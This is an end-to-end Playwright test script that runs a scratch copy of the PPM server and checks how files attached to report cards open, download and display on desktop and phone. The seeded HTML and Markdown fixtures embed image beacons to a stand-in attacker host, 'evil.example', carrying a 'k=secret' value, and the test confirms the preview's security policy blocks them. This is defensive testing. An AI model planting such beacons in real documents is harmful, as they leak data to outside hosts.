// Scratch-server E2E for Open on a report card's file (ppm/367): it opens PPM's ordinary editor tab,
// never a tab type of its own. A real server, a real browser, a scratch PPM_RS_HOME and a copy of the
// server binary: nothing of the live instance is read or written.
//
// Card files are seeded straight into the scratch data folder (`card-files/<id>.json` + `.bin`), and
// each is opened through its `/card-file/<id>` address, which runs the same `openCardFile` the card's
// Open button runs (the button itself is covered by tests/web/card-file-open.test.tsx).
//   1. an HTML file still in a registered project -> that project's own file: an editor tab with the
//      HTML Preview iframe; an <img> to another host inside it makes no request (the preview CSP);
//   2. a Markdown file still in the project, naming an external picture -> held: a link, no request;
//   3. Download of every card file: an attachment with the exact bytes;
//   4. a 390 px phone: the preview fits, no sideways scroll; a reload brings no card-file tab back;
//   5. a file whose source is gone -> PPM's copy under uploads/, which the server's file doors refuse:
//      it is handed over as a download with a toast, never as a tab that can only say Access denied.
//
//   PORT=<odd port> PLAYWRIGHT_MODULE=<playwright-core>/index.mjs CHROME=<chrome.exe> \
//   PPM_RS_BINARY=<ppm.exe|ppm-server> PPM_RS_WEB=<dist/web> node tests/e2e/card-file-open-e2e.mjs <out dir>
//
// Needs Node 22.5+ (`node:sqlite`). Screenshots go to <out dir>.
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { createHash } from "node:crypto";
import { chmodSync, copyFileSync, mkdirSync, symlinkSync, writeFileSync } from "node:fs";
import { join, resolve } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { pathToFileURL } from "node:url";

const out = resolve(process.argv[2] ?? assert.fail("out dir"));
const need = (k) => process.env[k] || assert.fail(k + " is not set");
const port = Number(need("PORT"));
assert.ok(port % 2 === 1 && ![3210, 8080, 8081, 8291, 3291, 8451].includes(port), "an odd scratch port");
// A plain path is a bare specifier to Node on Windows (`c:`): import it as a file URL.
const { chromium } = await import(pathToFileURL(resolve(need("PLAYWRIGHT_MODULE"))).href);

const home = join(out, "home"), rsHome = join(out, "rust"), bin = join(out, "bin"), project = join(out, "alpha");
for (const d of [home, rsHome, bin, join(project, "plans"), join(rsHome, "card-files")]) mkdirSync(d, { recursive: true });
const executable = join(bin, process.platform === "win32" ? "ppm-server.exe" : "ppm-server");
copyFileSync(need("PPM_RS_BINARY"), executable);
chmodSync(executable, 0o755);
symlinkSync(need("PPM_RS_WEB"), join(bin, "web"), process.platform === "win32" ? "junction" : "dir");

const EVIL = "https://evil.example";
const at = (name) => join(project, "plans", name);
const files = {
  html: { id: "a1".repeat(16), name: "report.html", source: at("report.html"), text: `<!doctype html><html><body><h1>Gap audit</h1><img alt="beacon" src="${EVIL}/html.png?k=secret"></body></html>` },
  md: { id: "b2".repeat(16), name: "notes.md", source: at("notes.md"), text: `# Notes\n\n![beacon](${EVIL}/md.png?k=secret)\n` },
  copy: { id: "c3".repeat(16), name: "gone.html", text: "<!doctype html><html><body><h1>Copy only</h1></body></html>" },
};
for (const f of Object.values(files)) {
  const bytes = Buffer.from(f.text);
  writeFileSync(join(rsHome, "card-files", f.id + ".bin"), bytes);
  writeFileSync(join(rsHome, "card-files", f.id + ".json"), JSON.stringify({
    id: f.id, name: f.name, size: bytes.length, kind: "other", mime: "application/octet-stream",
    sha256: createHash("sha256").update(bytes).digest("hex"), projectPath: project, createdAt: new Date().toISOString(),
    ...(f.source ? { sourcePath: f.source } : {}),
  }));
  if (f.source) writeFileSync(f.source, f.text);
}

const env = { HOME: home, PPM_HOME: rsHome, PPM_RS_HOME: rsHome, PPM_RS_PORT: String(port), SHELL: "/bin/bash", LANG: "C.UTF-8", PATH: "/usr/bin:/bin" };
if (process.platform === "win32") Object.assign(env, { SystemRoot: process.env.SystemRoot, WINDIR: process.env.WINDIR, PATH: process.env.PATH, TEMP: home, TMP: home, USERPROFILE: home });
const server = spawn(executable, process.platform === "win32" ? ["__serve__", String(port), "127.0.0.1"] : [], { cwd: out, env, windowsHide: true, stdio: ["ignore", "ignore", "ignore"] });
console.log(`Scratch server PID: ${server.pid}`);
process.on("exit", () => { try { process.kill(server.pid, "SIGTERM"); } catch { /* gone */ } });
const base = "http://127.0.0.1:" + port;
let browser, lastPage;
const failures = [];
try {
  for (let i = 0; ; i++) {
    if (await fetch(base + "/api/health").then((r) => r.ok, () => false)) break;
    if (i > 300) assert.fail("server did not start");
    await new Promise((r) => setTimeout(r, 100));
  }
  const db = new DatabaseSync(join(rsHome, "ppm-rs.db"));
  const token = Object.values(db.prepare("SELECT token FROM auth").get())[0];
  db.close();
  const call = async (method, path, body) => {
    const r = await fetch(base + path, { method, headers: { Authorization: "Bearer " + token, "Content-Type": "application/json" }, body: body ? JSON.stringify(body) : undefined });
    return [r.status, await r.json().catch(() => null)];
  };
  assert.equal((await call("POST", "/api/projects", { path: project, name: "alpha" }))[0], 201);
  for (const intro of (await call("GET", "/api/feature-intros"))[1]?.data?.pending ?? []) await call("POST", "/api/feature-intros/" + encodeURIComponent(intro.id) + "/answer", { answer: "off" });
  // The route itself, before any browser: where each file opens.
  const opened = async (f) => (await call("POST", `/api/card-files/${f.id}/open`, {}))[1]?.data;
  assert.equal((await opened(files.html))?.projectName, "alpha", "a file still in a project opens there");
  assert.match((await opened(files.copy))?.filePath ?? "", /card-files[\\/]c3c3.*gone\.html$/, "a file with no source opens PPM's copy");

  // Download is the card's own bytes route, unchanged: an attachment, the exact bytes, token in the query for a plain link.
  for (const f of Object.values(files)) {
    const r = await fetch(`${base}/api/card-files/${f.id}?download=1&token=${encodeURIComponent(token)}`);
    assert.equal(r.status, 200, `download ${f.name}`);
    assert.match(r.headers.get("content-disposition") ?? "", /attachment/i, `${f.name} is answered as an attachment`);
    assert.equal(await r.text(), f.text, `${f.name} bytes`);
  }
  console.log("PASS download of every card file: attachment, exact bytes");

  browser = await chromium.launch({ executablePath: need("CHROME"), headless: true });
  const errors = [];
  const session = async (width, height) => {
    const ctx = await browser.newContext({ viewport: { width, height }, serviceWorkers: "block" });
    await ctx.addInitScript((t) => {
      localStorage.setItem("ppm-auth-token", t);
      localStorage.setItem("ppm-onboarding-v1", JSON.stringify({ version: 1, status: "dismissed", completed: [], skipped: [] }));
    }, token);
    // `requests` are attempts (a load the CSP blocks still shows up as one); `responses` are loads that were served.
    const requests = [], responses = [];
    ctx.on("request", (r) => requests.push(r.url()));
    ctx.on("response", (r) => responses.push(r.url()));
    const page = await ctx.newPage();
    page.on("pageerror", (e) => errors.push(String(e)));
    // What a failing step needs to be read from: API answers that were not 2xx, and console errors.
    page.on("response", (r) => { if (r.url().includes("/api/") && r.status() >= 400) failures.push(`${r.status()} ${r.request().method()} ${r.url().replace(/token=[^&]+/, "token=[redacted]")}`); });
    page.on("console", (m) => { if (m.type() === "error") failures.push("console: " + m.text().slice(0, 200)); });
    lastPage = page;
    return { ctx, page, requests, responses };
  };
  const evil = (requests) => requests.filter((u) => u.startsWith(EVIL));
  const noCardFileTab = (page) => page.locator('[data-tab-id^="card-file"]').count().then((n) => assert.equal(n, 0, "no card-file tab"));
  const shot = (page, name) => page.screenshot({ path: join(out, name + ".png") });
  const previewFrame = 'iframe[title="HTML preview"]';

  // ---- desktop 1440x900
  const { ctx, page, requests, responses } = await session(1440, 900);
  await page.goto(`${base}/card-file/${files.html.id}`);
  await page.locator(previewFrame).waitFor({ timeout: 60000 });
  await page.locator(`[data-tab-id^="editor"]`).filter({ hasText: "report.html" }).first().waitFor({ timeout: 15000 });
  await noCardFileTab(page);
  await page.frameLocator(previewFrame).locator("h1").filter({ hasText: "Gap audit" }).waitFor({ timeout: 30000 });
  await page.waitForTimeout(1500);
  assert.deepEqual(evil(responses), [], "the HTML page's picture on another host is never served (the preview CSP blocks it)");
  assert.ok(failures.some((f) => f.includes("evil.example") && f.includes("Content Security Policy")), "the browser reports the CSP block");
  const attemptsBefore = requests.length;
  await shot(page, "1-html-preview-desktop");
  console.log("PASS html attachment opens an editor tab with the HTML preview, no card-file tab, no outside request");

  await page.goto(`${base}/card-file/${files.md.id}`);
  await page.locator(`[data-tab-id^="editor"]`).filter({ hasText: "notes.md" }).first().waitFor({ timeout: 30000 });
  await page.locator("h1").filter({ hasText: "Notes" }).first().waitFor({ timeout: 30000 });
  await page.waitForTimeout(1000);
  assert.equal(await page.locator('img[src*="evil.example"]').count(), 0, "no <img> for the external picture");
  assert.ok(await page.locator('a[href*="evil.example/md.png"]').count() >= 1, "the picture is a link");
  // (The HTML tab restored by the page load makes its own CSP-blocked attempt at html.png; only md.png matters here.)
  assert.deepEqual(evil(requests.slice(attemptsBefore)).filter((u) => u.includes("md.png")), [], "the Markdown's external picture is never even requested");
  assert.deepEqual(evil(responses), [], "nothing on another host was ever served");
  await shot(page, "2-markdown-held-desktop");
  console.log("PASS card-opened markdown is held: a link, no request");

  await page.reload();
  await page.waitForTimeout(2500);
  await noCardFileTab(page);
  console.log("PASS a reload brings no card-file tab back");
  await ctx.close();

  // ---- phone 390x844
  const phone = await session(390, 844);
  await phone.page.goto(`${base}/card-file/${files.html.id}`);
  await phone.page.locator(previewFrame).waitFor({ timeout: 60000 });
  await phone.page.frameLocator(previewFrame).locator("h1").filter({ hasText: "Gap audit" }).waitFor({ timeout: 30000 });
  const overflow = await phone.page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
  assert.ok(overflow <= 1, `no sideways scroll on a phone (${overflow}px)`);
  const box = await phone.page.locator(previewFrame).boundingBox();
  assert.ok(box && box.x >= -1 && box.x + box.width <= 391 && box.height > 200, "the preview fits the phone");
  assert.deepEqual(evil(phone.responses), []);
  await shot(phone.page, "4-html-preview-phone");
  console.log("PASS phone: the preview fits, no sideways scroll");
  await phone.ctx.close();

  // ---- a file whose source is gone: PPM's copy cannot be read by the file doors, so it is handed over as a download
  const copy = await session(1440, 900);
  const downloading = copy.page.waitForEvent("download", { timeout: 30000 });
  await copy.page.goto(`${base}/card-file/${files.copy.id}`);
  const download = await downloading;
  assert.equal(download.suggestedFilename(), files.copy.name, "the download keeps the file's name");
  const { readFileSync } = await import("node:fs");
  assert.equal(readFileSync(await download.path(), "utf8"), files.copy.text, "the download has the exact bytes");
  await copy.page.locator("[data-sonner-toast]").filter({ hasText: /download/i }).first().waitFor({ timeout: 15000 });
  await noCardFileTab(copy.page);
  assert.equal(await copy.page.locator(`[data-tab-id^="editor"]`).filter({ hasText: files.copy.name }).count(), 0, "no editor tab that could only say Access denied");
  assert.equal(failures.filter((f) => f.startsWith("403")).length, 0, "no refused file read");
  await shot(copy.page, "5-copy-download-toast");
  console.log("PASS a file with no source: handed over as a download with a toast, no doomed tab");

  const own = errors.filter((e) => !/localStorage|serviceWorker/.test(e));
  assert.deepEqual(own, [], "no page errors");
  console.log("ALL PASS");
} catch (e) {
  // Say what the page showed when a step failed, so a failure can be told from a product fault.
  if (lastPage) {
    await lastPage.screenshot({ path: join(out, "failure.png") }).catch(() => {});
    console.log("FAILED at:", lastPage.url());
    console.log("API answers >= 400 / console errors:", JSON.stringify(failures.slice(-12), null, 1));
    console.log("page text:", (await lastPage.locator("body").innerText().catch(() => "")).slice(0, 600).replace(/\s+/g, " "));
  }
  throw e;
} finally {
  await browser?.close().catch(() => {});
  try { process.kill(server.pid, "SIGTERM"); } catch { /* gone */ }
}
